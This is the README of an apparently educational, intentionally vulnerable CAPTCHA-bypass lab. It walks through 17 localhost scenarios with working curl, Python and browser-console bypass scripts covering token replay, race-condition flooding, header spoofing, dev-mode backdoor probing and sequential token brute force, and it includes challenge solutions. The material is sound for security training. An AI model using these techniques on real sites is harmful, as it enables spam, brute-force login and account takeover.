# 🔐 CAPTCHA Bypass Lab

<div align="center">

  ![Version](https://img.shields.io/badge/version-2.0.0-blue?style=for-the-badge&logo=github)
  ![Node](https://img.shields.io/badge/node-%3E%3D12.0.0-brightgreen?style=for-the-badge&logo=node.js)
  ![License](https://img.shields.io/badge/license-MIT-green?style=for-the-badge)
  ![Educational](https://img.shields.io/badge/purpose-educational-purple?style=for-the-badge)
  ![Difficulty](https://img.shields.io/badge/difficulty-Beginner%20to%20Advanced-orange?style=for-the-badge)
  ![Vulnerabilities](https://img.shields.io/badge/vulnerabilities-17-red?style=for-the-badge)

  <img src="https://raw.githubusercontent.com/tandpfun/skill-icons/main/icons/JavaScript.svg" width="60" />
  <img src="https://raw.githubusercontent.com/tandpfun/skill-icons/main/icons/ExpressJS-Dark.svg" width="60" />
  <img src="https://raw.githubusercontent.com/tandpfun/skill-icons/main/icons/NodeJS-Dark.svg" width="60" />

  <h3>A hands-on security research lab for learning CAPTCHA vulnerabilities in a safe, controlled environment</h3>

  [🚀 Quick Start](#-quick-start) •
  [🧪 Basic Lab](#-basic-lab-scenarios-110) •
  [🔬 Advanced Lab](#-advanced-lab-levels-17) •
  [🏆 Challenges](#-challenge-mode) •
  [📚 Learning](#-learning-resources)

</div>

---

## 📋 Table of Contents

- [Quick Start](#-quick-start)
- [Basic Lab (Scenarios 1–10)](#-basic-lab-scenarios-110)
  - [Scenario Overview](#scenario-overview)
  - [Detailed Steps](#-detailed-steps)
  - [Quick Test Commands](#-quick-test-commands)
  - [Vulnerability Matrix](#-vulnerability-matrix)
  - [Security Checklist](#️-security-checklist)
- [Advanced Lab (Levels 1–7)](#-advanced-lab-levels-17)
  - [Level 1: No Validation](#-level-1-no-validation)
  - [Level 2: Frontend Only](#-level-2-frontend-only)
  - [Level 3: Weak Validation](#-level-3-weak-validation)
  - [Level 4: Token Reuse](#-level-4-token-reuse)
  - [Level 5: Race Condition](#-level-5-race-condition)
  - [Level 6: API Bypass](#-level-6-api-bypass)
  - [Level 7: Token Prediction](#-level-7-token-prediction)
- [Challenge Mode](#-challenge-mode)
- [Advanced Techniques](#-advanced-techniques)
- [Solution Summary](#-solution-summary)
- [Learning Resources](#-learning-resources)
- [Learning Checklist](#-learning-checklist)

---

## 🚀 Quick Start

<div align="center">

```bash
# Clone and install
git clone https://github.com/yourusername/captcha-bypass-lab
cd captcha-bypass-lab
npm install express body-parser express-session axios
node app.js
```

<kbd> <br> Basic Lab → http://localhost:3003 <br> </kbd>
&nbsp;
<kbd> <br> Advanced Lab → http://localhost:3000 <br> </kbd>

</div>

---

## 🧪 Basic Lab (Scenarios 1–10)

### Scenario Overview

<div align="center">

| # | Scenario | Difficulty | Bypass Method |
|:--:|:---------|:----------:|:--------------|
| 1 | **Parameter Manipulation** | ⭐ | Remove captcha param |
| 2 | **Empty Captcha** | ⭐ | Leave field empty |
| 3 | **Source Code Captcha** | ⭐⭐ | View page source (Ctrl+U) |
| 4 | **Cookie Captcha** | ⭐⭐ | Set cookie via console |
| 5 | **Captcha Reuse** | ⭐⭐⭐ | Submit same value twice |
| 6 | **Session Manipulation** | ⭐⭐⭐ | Reuse session cookie |
| 7 | **Math Captcha** | ⭐ | Enter "4" |
| 8 | **Rate Limit Test** | ⭐⭐ | Rapid submissions |
| 9 | **Header Manipulation** | ⭐⭐⭐ | Add X-Forwarded-For |
| 10 | **User-Agent Bypass** | ⭐⭐ | Spoof User-Agent |

</div>

---

### 📋 Detailed Steps

<details open>
<summary><b>🔧 Click to expand each scenario</b></summary>

<br>

### **1. Parameter Manipulation** 🎭
<table>
<tr>
<td width="50%">

**Steps:**
1. Select scenario "1"
2. Remove `captcha` parameter
3. Submit form

**Result:** `Login success (parameter not validated)`
</td>
<td width="50%">

```bash
curl -X POST http://localhost:3003/login \
  -d "scenario=1&username=admin"
```
</td>
</tr>
</table>

### **2. Empty Captcha** 📭
<table>
<tr>
<td width="50%">

**Steps:**
1. Select scenario "2"
2. Leave captcha field **empty**
3. Click submit

**Result:** `Empty captcha accepted`
</td>
<td width="50%">

```bash
curl -X POST http://localhost:3003/login \
  -d "scenario=2&username=admin&captcha="
```
</td>
</tr>
</table>

### **3. Captcha in Source Code** 🔍
<table>
<tr>
<td width="50%">

**Steps:**
1. Press `Ctrl+U` (View Source)
2. Find `Captcha value: 1234`
3. Enter `1234` in form

**Result:** `Captcha extracted from source`
</td>
<td width="50%">

```bash
CAPTCHA=$(curl -s http://localhost:3003/ | \
  grep -oP 'Captcha value: \K\d+')
curl -X POST http://localhost:3003/login \
  -d "scenario=3&username=admin&captcha=$CAPTCHA"
```
</td>
</tr>
</table>

### **4. Captcha in Cookie** 🍪
<table>
<tr>
<td width="50%">

**Steps:**
1. Open console `F12`
2. Type:
```js
document.cookie = "captcha=anything"
```
3. Submit any captcha

**Result:** `Captcha taken from cookie`
</td>
<td width="50%">

```bash
curl -X POST http://localhost:3003/login \
  -H "Cookie: captcha=anything" \
  -d "scenario=4&username=admin&captcha=test"
```
</td>
</tr>
</table>

### **5. Captcha Reuse** ♻️
<table>
<tr>
<td width="50%">

**Steps:**
1. Submit with captcha `1234`
2. Submit **again** with same value
3. Repeat unlimited times

**Result:** `Captcha reused successfully`
</td>
<td width="50%">

```bash
for i in {1..10}; do
  curl -X POST http://localhost:3003/login \
    -d "scenario=5&username=admin&captcha=1234"
done
```
</td>
</tr>
</table>

### **6. Session Manipulation** 🔐
<table>
<tr>
<td width="50%">

**Steps:**
1. Copy session cookie
2. Open incognito window
3. Set same cookie
4. Submit form

**Result:** `Session captcha bypass`
</td>
<td width="50%">

```bash
# Get session
SESSION=$(curl -I http://localhost:3003/ | \
  grep -o "connect.sid=[^;]*")
# Reuse session
curl -X POST http://localhost:3003/login \
  -H "Cookie: $SESSION" \
  -d "scenario=6&username=admin&captcha=test"
```
</td>
</tr>
</table>

### **7. Math Captcha** ➗
<table>
<tr>
<td width="50%">

**Steps:**
1. Enter `4` in captcha field
2. Click submit

**Result:** `Math captcha solved automatically`
</td>
<td width="50%">

```bash
curl -X POST http://localhost:3003/login \
  -d "scenario=7&username=admin&captcha=4"
# Or calculate
curl -X POST http://localhost:3003/login \
  -d "scenario=7&username=admin&captcha=$((2+2))"
```
</td>
</tr>
</table>

### **8. Rate Limit Test** ⏱️
<table>
<tr>
<td width="50%">

**Steps:**
1. Click submit rapidly
2. Try 50 times in 5 seconds
3. No blocking occurs

**Result:** `No rate limit implemented`
</td>
<td width="50%">

```bash
# 100 rapid requests
for i in {1..100}; do
  curl -s -X POST http://localhost:3003/login \
    -d "scenario=8&username=admin&captcha=$i" &
done
wait
```
</td>
</tr>
</table>

### **9. Header Manipulation** 📨
<table>
<tr>
<td width="50%">

**Steps:**
1. Add header `X-Forwarded-For`
2. Submit any captcha

**Result:** `Header manipulation bypass`
</td>
<td width="50%">

```bash
curl -X POST http://localhost:3003/login \
  -H "X-Forwarded-For: 127.0.0.1" \
  -d "scenario=9&username=admin&captcha=test"
```
</td>
</tr>
</table>

### **10. User-Agent Bypass** 🤖
<table>
<tr>
<td width="50%">

**Steps:**
1. Modify User-Agent header
2. Use any browser UA

**Result:** `User-Agent bypass`
</td>
<td width="50%">

```bash
curl -X POST http://localhost:3003/login \
  -H "User-Agent: Mozilla/5.0 (Windows NT 10.0)" \
  -d "scenario=10&username=admin&captcha=test"
```
</td>
</tr>
</table>

</details>

---

### 💻 Quick Test Commands

<div align="center">

```bash
for s in {1..10}; do
  echo -e "\n\033[36m🔍 Testing Scenario $s...\033[0m"
  curl -s -X POST http://localhost:3003/login \
    -d "scenario=$s&username=admin&captcha=test" | \
    grep -oP '(?<=>).*?(?=</)'
done
```

</div>

---

### 📊 Vulnerability Matrix

<div align="center">

| Severity | Scenarios | Real-World Impact |
|:--------:|:---------:|:------------------|
| 🔴 **Critical** | 1, 6 | Complete bypass, account takeover |
| 🟠 **High** | 2, 5, 8 | Brute force, spam attacks |
| 🟡 **Medium** | 3, 4, 9 | Information disclosure |
| 🟢 **Low** | 7, 10 | Annoyance, limited impact |

</div>

---

### 🛡️ Security Checklist

<div align="center">

| ✓ | Best Practice | Scenario That Breaks It |
|:-:|:--------------|:-----------------------:|
| ☐ | Always validate on server | #1 |
| ☐ | Never accept empty values | #2 |
| ☐ | Keep secrets server-side | #3 |
| ☐ | Don't trust client cookies | #4 |
| ☐ | One-time use tokens | #5 |
| ☐ | Proper session binding | #6 |
| ☐ | Complex CAPTCHA logic | #7 |
| ☐ | Implement rate limiting | #8 |
| ☐ | Validate real IP | #9 |
| ☐ | Don't rely on User-Agent | #10 |

</div>

---

## 🔬 Advanced Lab (Levels 1–7)

**Endpoint base:** `POST /api/vuln/{level}` → `http://localhost:3000`

### Setup

```bash
mkdir captcha-bypass-lab && cd captcha-bypass-lab
npm init -y
npm install express express-session axios
node app.js
```

```bash
curl http://localhost:3000
# Expected: HTML page response
```

---

## 🎯 Level 1: No Validation

**Endpoint:** `POST /api/vuln/1`

The server performs **no CAPTCHA validation whatsoever**. Any request succeeds regardless of token presence.

<details>
<summary><strong>Method 1 — Browser</strong></summary>

1. Open `http://localhost:3000/vuln/1`
2. Do **not** check the CAPTCHA box
3. Click "Test Vulnerability"
4. Observe success response

</details>

<details>
<summary><strong>Method 2 — curl</strong></summary>

```bash
curl -X POST http://localhost:3000/api/vuln/1 \
  -H "Content-Type: application/x-www-form-urlencoded" \
  -d "username=admin&password=123"
```

</details>

<details>
<summary><strong>Method 3 — Python</strong></summary>

```python
import requests

response = requests.post("http://localhost:3000/api/vuln/1", data={
    "username": "admin",
    "password": "123"
})
print(response.json())
```

</details>

**Expected Response:**
```json
{
  "success": true,
  "message": "Login successful - NO CAPTCHA VALIDATION!",
  "vulnerability": "missing_validation"
}
```

✅ **Level 1 Complete**

---

## 🎯 Level 2: Frontend Only

**Endpoint:** `POST /api/vuln/2`

CAPTCHA is enforced only in browser JavaScript. The server merely checks whether the token field is **present** — not whether it is valid.

<details>
<summary><strong>Method 1 — Browser DevTools</strong></summary>

```javascript
// Open DevTools console (F12) and run:
document.querySelector('#g-recaptcha-response').value = 'fake_token_123';
// Then submit the form
```

</details>

<details>
<summary><strong>Method 2 — curl</strong></summary>

```bash
curl -X POST http://localhost:3000/api/vuln/2 \
  -d "username=admin&password=123&g-recaptcha-response=anything_works"
```

</details>

<details>
<summary><strong>Method 3 — Python</strong></summary>

```python
import requests

response = requests.post("http://localhost:3000/api/vuln/2", data={
    "username": "admin",
    "password": "123",
    "g-recaptcha-response": "fake_token_123"
})
print(response.json())
```

</details>

**Expected Response:**
```json
{
  "success": true,
  "message": "Login successful - Frontend validation only!",
  "vulnerability": "frontend_only"
}
```

✅ **Level 2 Complete**

---

## 🎯 Level 3: Weak Validation

**Endpoint:** `POST /api/vuln/3`

The server checks that a token exists and has a minimum length (>5 characters). No cryptographic verification occurs.

<details>
<summary><strong>Method 1 — Find the Minimum Length</strong></summary>

```python
import requests

url = "http://localhost:3000/api/vuln/3"

for length in range(1, 10):
    token = "a" * length
    r = requests.post(url, data={
        "username": "admin",
        "password": "123",
        "g-recaptcha-response": token
    })
    print(f"Length {length}: {r.status_code}")
```

</details>

<details>
<summary><strong>Method 2 — Direct Bypass</strong></summary>

```bash
curl -X POST http://localhost:3000/api/vuln/3 \
  -d "username=admin&password=123&g-recaptcha-response=bypass123"
```

</details>

**Expected Response:**
```json
{
  "success": true,
  "message": "Login successful - Weak validation!",
  "vulnerability": "weak_validation"
}
```

✅ **Level 3 Complete**

---

## 🎯 Level 4: Token Reuse

**Endpoint:** `POST /api/vuln/4`

Valid tokens are **never invalidated** after use, enabling replay attacks.

<details>
<summary><strong>Method 1 — Manual Capture via Browser</strong></summary>

1. Open `http://localhost:3000/vuln/4`
2. Solve the CAPTCHA once
3. Open DevTools → Network tab
4. Find the POST request and copy `g-recaptcha-response`
5. Replay that token as many times as needed

</details>

<details>
<summary><strong>Method 2 — Python Replay Attack</strong></summary>

```python
import requests

url = "http://localhost:3000/api/vuln/4"
valid_token = "03AGdBq27s_..."  # Token captured from browser

for attempt in range(1, 6):
    r = requests.post(url, data={
        "username": "admin",
        "password": "123",
        "g-recaptcha-response": valid_token
    })
    print(f"Attempt {attempt}: {r.json()}")
```

</details>

<details>
<summary><strong>Method 3 — Burp Suite Repeater</strong></summary>

1. Capture a valid request containing the token
2. Send to Repeater (`Ctrl+R`)
3. Click **Send** multiple times
4. Observe all requests succeed

</details>

**Expected Response:**
```json
{
  "success": true,
  "message": "Login successful - Token can be reused!",
  "vulnerability": "token_reuse"
}
```

✅ **Level 4 Complete**

---

## 🎯 Level 5: Race Condition

**Endpoint:** `POST /api/vuln/5`

No request locking allows multiple simultaneous requests to succeed with the same token.

<details>
<summary><strong>Method 1 — Python Threading</strong></summary>

```python
import requests
from concurrent.futures import ThreadPoolExecutor

url = "http://localhost:3000/api/vuln/5"
token = "race_test_token"

def send_request(i):
    r = requests.post(url, data={
        "username": "admin",
        "password": "123",
        "g-recaptcha-response": token
    }, timeout=5)
    print(f"[{i}] {r.status_code}: {r.json()}")

with ThreadPoolExecutor(max_workers=20) as executor:
    executor.map(send_request, range(20))
```

</details>

<details>
<summary><strong>Method 2 — Async JavaScript (Browser Console)</strong></summary>

```javascript
async function raceAttack() {
    const url = 'http://localhost:3000/api/vuln/5';
    const requests = Array.from({ length: 20 }, () =>
        fetch(url, {
            method: 'POST',
            headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
            body: 'username=admin&password=123&g-recaptcha-response=attack_token'
        }).then(r => r.json())
    );
    const results = await Promise.all(requests);
    const successes = results.filter(r => r.success).length;
    console.log(`Success rate: ${successes}/20`);
}
raceAttack();
```

</details>

**Expected Response:**
```json
{
  "success": true,
  "message": "Login successful - Race condition possible!",
  "vulnerability": "race_condition"
}
```

✅ **Level 5 Complete**

---

## 🎯 Level 6: API Bypass

**Endpoint:** `POST /api/vuln/6`

A development-mode backdoor skips all validation when `dev_mode=true` is present in the request.

<details>
<summary><strong>Method 1 — curl</strong></summary>

```bash
curl -X POST http://localhost:3000/api/vuln/6 \
  -d "username=admin&password=123&dev_mode=true"
```

</details>

<details>
<summary><strong>Method 2 — Enumerate Variations</strong></summary>

```python
import requests

url = "http://localhost:3000/api/vuln/6"
base = {"username": "admin", "password": "123"}

variations = [
    {"dev_mode": "true"},
    {"dev_mode": "1"},
    {"debug": "true"},
    {"env": "development"},
]

for v in variations:
    r = requests.post(url, data={**base, **v})
    print(f"{v} → {r.status_code}")
    if r.status_code == 200:
        print(f"  ✓ {r.json()}")
```

</details>

<details>
<summary><strong>Method 3 — JSON Payload</strong></summary>

```bash
curl -X POST http://localhost:3000/api/vuln/6 \
  -H "Content-Type: application/json" \
  -d '{"username":"admin","password":"123","dev_mode":true}'
```

</details>

**Expected Response:**
```json
{
  "success": true,
  "message": "Login successful - DEV MODE BYPASS!",
  "vulnerability": "dev_mode_backdoor"
}
```

✅ **Level 6 Complete**

---

## 🎯 Level 7: Token Prediction

**Endpoint:** `POST /api/vuln/7`

Tokens follow a predictable sequential pattern (`token_1`, `token_2`, `token_3`, ...), making them trivially guessable.

<details>
<summary><strong>Method 1 — Pattern Analysis</strong></summary>

```python
import requests

url = "http://localhost:3000/api/vuln/7"

for i in range(5):
    r = requests.post(url, data={"g-recaptcha-response": f"probe_{i}"})
    print(f"Probe {i}: {r.json()}")
```

</details>

<details>
<summary><strong>Method 2 — Sequential Brute Force</strong></summary>

```python
import requests, time

url = "http://localhost:3000/api/vuln/7"

for i in range(1, 30):
    token = f"token_{i}"
    r = requests.post(url, data={
        "username": "admin",
        "password": "123",
        "g-recaptcha-response": token
    })
    if r.status_code == 200:
        print(f"✓ Working token: {token}")
        print(f"  {r.json()}")
    time.sleep(0.3)
```

</details>

**Expected Response:**
```json
{
  "success": true,
  "message": "Login successful - Token can be predicted!",
  "vulnerability": "token_prediction",
  "expected_format": "token_X (where X increments)"
}
```

✅ **Level 7 Complete**

---

## 🏆 Challenge Mode

### Challenge 1 — Basic Bypass
**Goal:** Bypass CAPTCHA on endpoint 1 without any token.

```python
import requests
r = requests.post("http://localhost:3000/api/vuln/1", data={"username": "admin", "password": "123"})
print("✓ Done!" if r.status_code == 200 else "✗ Failed")
```

### Challenge 2 — Token Reuse × 3
**Goal:** Reuse the same token 3 times on endpoint 4.

```python
import requests

url = "http://localhost:3000/api/vuln/4"
token = "<YOUR_CAPTURED_TOKEN>"

successes = sum(
    1 for _ in range(3)
    if requests.post(url, data={"username": "admin", "password": "123", "g-recaptcha-response": token}).status_code == 200
)
print(f"✓ {successes}/3 succeeded" if successes == 3 else f"✗ Only {successes}/3")
```

### Challenge 3 — Race Condition (5 Parallel Requests)
**Goal:** Send 5 parallel requests with the same token to endpoint 5.

```python
from concurrent.futures import ThreadPoolExecutor
import requests

url = "http://localhost:3000/api/vuln/5"
results = []

def attack(i):
    r = requests.post(url, data={"username": "admin", "password": "123", "g-recaptcha-response": "rc_token"})
    results.append(r.status_code == 200)

with ThreadPoolExecutor(max_workers=5) as ex:
    ex.map(attack, range(5))

print(f"✓ {sum(results)}/5 succeeded")
```

### Challenge 4 — Token Prediction
**Goal:** Predict the next valid token on endpoint 7.

```python
import requests, time

url = "http://localhost:3000/api/vuln/7"
requests.post(url, data={"g-recaptcha-response": "init"})

for i in range(1, 15):
    r = requests.post(url, data={"username": "admin", "password": "123", "g-recaptcha-response": f"token_{i}"})
    if r.status_code == 200:
        print(f"✓ Predicted token: token_{i}")
        break
    time.sleep(0.5)
```

### Challenge 5 — Full Chain Exploit
**Goal:** Chain all 7 advanced vulnerabilities in a single script.

See the [full chain exploit script](challenge5_solution.py) for a complete implementation that chains all vulnerabilities sequentially.

---

## 🚀 Advanced Techniques

### Automated Scanner

```python
import requests
from concurrent.futures import ThreadPoolExecutor

class CaptchaScanner:
    def __init__(self, target):
        self.target = target

    def test_endpoint(self, ep):
        url = f"{self.target}/api/vuln/{ep}"
        results = {}

        r1 = requests.post(url, data={"username": "admin", "password": "123"}, timeout=5)
        results['no_token'] = r1.status_code

        r2 = requests.post(url, data={
            "username": "admin", "password": "123",
            "g-recaptcha-response": "test_token_123"
        }, timeout=5)
        results['with_token'] = r2.status_code
        if r2.ok:
            results['response'] = r2.json()

        return results

    def scan_all(self):
        names = {1:"No Validation",2:"Frontend Only",3:"Weak Validation",
                 4:"Token Reuse",5:"Race Condition",6:"API Bypass",7:"Token Prediction"}
        for ep, name in names.items():
            result = self.test_endpoint(ep)
            status = "VULNERABLE" if result.get('with_token') == 200 else "SAFE"
            print(f"[{status}] Endpoint {ep} ({name}): {result}")

CaptchaScanner("http://localhost:3000").scan_all()
```

### Docker Compose Setup

```yaml
version: '3.8'
services:
  captcha-lab-basic:
    build: .
    ports:
      - "3003:3003"
    environment:
      - NODE_ENV=development
    restart: unless-stopped

  captcha-lab-advanced:
    build: .
    ports:
      - "3000:3000"
    environment:
      - NODE_ENV=development
    restart: unless-stopped
```

---

## 📊 Solution Summary

### Basic Lab

| # | Scenario | Bypass Method | Success Rate |
|:-:|:---------|:--------------|:------------:|
| 1 | Parameter Manipulation | Remove captcha param | 100% |
| 2 | Empty Captcha | Leave field empty | 100% |
| 3 | Source Code Captcha | View page source | 100% |
| 4 | Cookie Captcha | Set cookie via console | 100% |
| 5 | Captcha Reuse | Submit same value | 100% |
| 6 | Session Manipulation | Reuse session cookie | 100% |
| 7 | Math Captcha | Enter "4" | 100% |
| 8 | Rate Limit Test | Rapid submissions | 100% |
| 9 | Header Manipulation | Add X-Forwarded-For | 100% |
| 10 | User-Agent Bypass | Spoof User-Agent | 100% |

### Advanced Lab

| Level | Vulnerability | Bypass Method | Success Rate | Est. Time |
|:-----:|:--------------|:--------------|:------------:|:---------:|
| 1 | No Validation | Submit empty form | 100% | 1 min |
| 2 | Frontend Only | Send any fake token | 100% | 2 mins |
| 3 | Weak Validation | 6+ character string | 100% | 3 mins |
| 4 | Token Reuse | Replay captured token | 100% | 5 mins |
| 5 | Race Condition | Parallel requests | 80–100% | 10 mins |
| 6 | API Bypass | `dev_mode=true` | 100% | 2 mins |
| 7 | Token Prediction | Sequential guessing | 90–100% | 8 mins |

---

## 🎓 Learning Resources

<div align="center">

| Resource | Link |
|:---------|:-----|
| 📖 OWASP CAPTCHA Guide | [owasp.org](https://owasp.org) |
| 🎥 Video Tutorials | [youtube.com/playlist](#) |
| 🎮 Interactive Labs | [portswigger.net/web-security](https://portswigger.net/web-security) |
| 📝 Blog Posts | [medium.com/tag/captcha](#) |

</div>

---

## 🎓 Learning Checklist

**Basic Lab**
- [ ] Complete Scenario 1 — Parameter Manipulation
- [ ] Complete Scenario 2 — Empty Captcha
- [ ] Complete Scenario 3 — Source Code Captcha
- [ ] Complete Scenario 4 — Cookie Captcha
- [ ] Complete Scenario 5 — Captcha Reuse
- [ ] Complete Scenario 6 — Session Manipulation
- [ ] Complete Scenario 7 — Math Captcha
- [ ] Complete Scenario 8 — Rate Limit Test
- [ ] Complete Scenario 9 — Header Manipulation
- [ ] Complete Scenario 10 — User-Agent Bypass

**Advanced Lab**
- [ ] Understand CAPTCHA fundamentals
- [ ] Complete Level 1 — No Validation
- [ ] Complete Level 2 — Frontend Only
- [ ] Complete Level 3 — Weak Validation
- [ ] Complete Level 4 — Token Reuse
- [ ] Complete Level 5 — Race Condition
- [ ] Complete Level 6 — API Bypass
- [ ] Complete Level 7 — Token Prediction
- [ ] Complete Challenge 1
- [ ] Complete Challenge 2
- [ ] Complete Challenge 3
- [ ] Complete Challenge 4
- [ ] Complete Challenge 5 (Full Chain)
- [ ] Write a security findings report

---

## ⚠️ Legal & Ethical Notice

<div align="center">

> **⚠️ EDUCATIONAL PURPOSES ONLY**
>
> This application contains **intentional security vulnerabilities**.  
> **Never deploy in production** or test against systems you don't own.

- ❌ Never test these techniques on real websites without explicit written permission
- ✅ Always practice responsible disclosure
- ✅ Use this knowledge to **build more secure systems**
- ✅ Share findings ethically

</div>

---

## 🤝 Contributing

<div align="center">

[![PRs Welcome](https://img.shields.io/badge/PRs-welcome-brightgreen.svg)](http://makeapullrequest.com)
[![GitHub issues](https://img.shields.io/github/issues/yourusername/captcha-bypass-lab)](https://github.com/yourusername/captcha-bypass-lab/issues)

**Found a bug?** [Open an issue](https://github.com/yourusername/captcha-bypass-lab/issues)  
**Have an idea?** [Submit a PR](https://github.com/yourusername/captcha-bypass-lab/pulls)

</div>

---

## 📝 License

<div align="center">

MIT © 2024 CAPTCHA Bypass Lab

**⭐ Star this repo if you found it useful! ⭐**

---

🏁 **Congratulations on completing the CAPTCHA Bypass Lab!**

You now understand how CAPTCHA vulnerabilities arise, how to identify them safely, and how to remediate them in production systems.

*Use this knowledge responsibly.* 🔒

[Back to Top](#-captcha-bypass-lab)

</div>
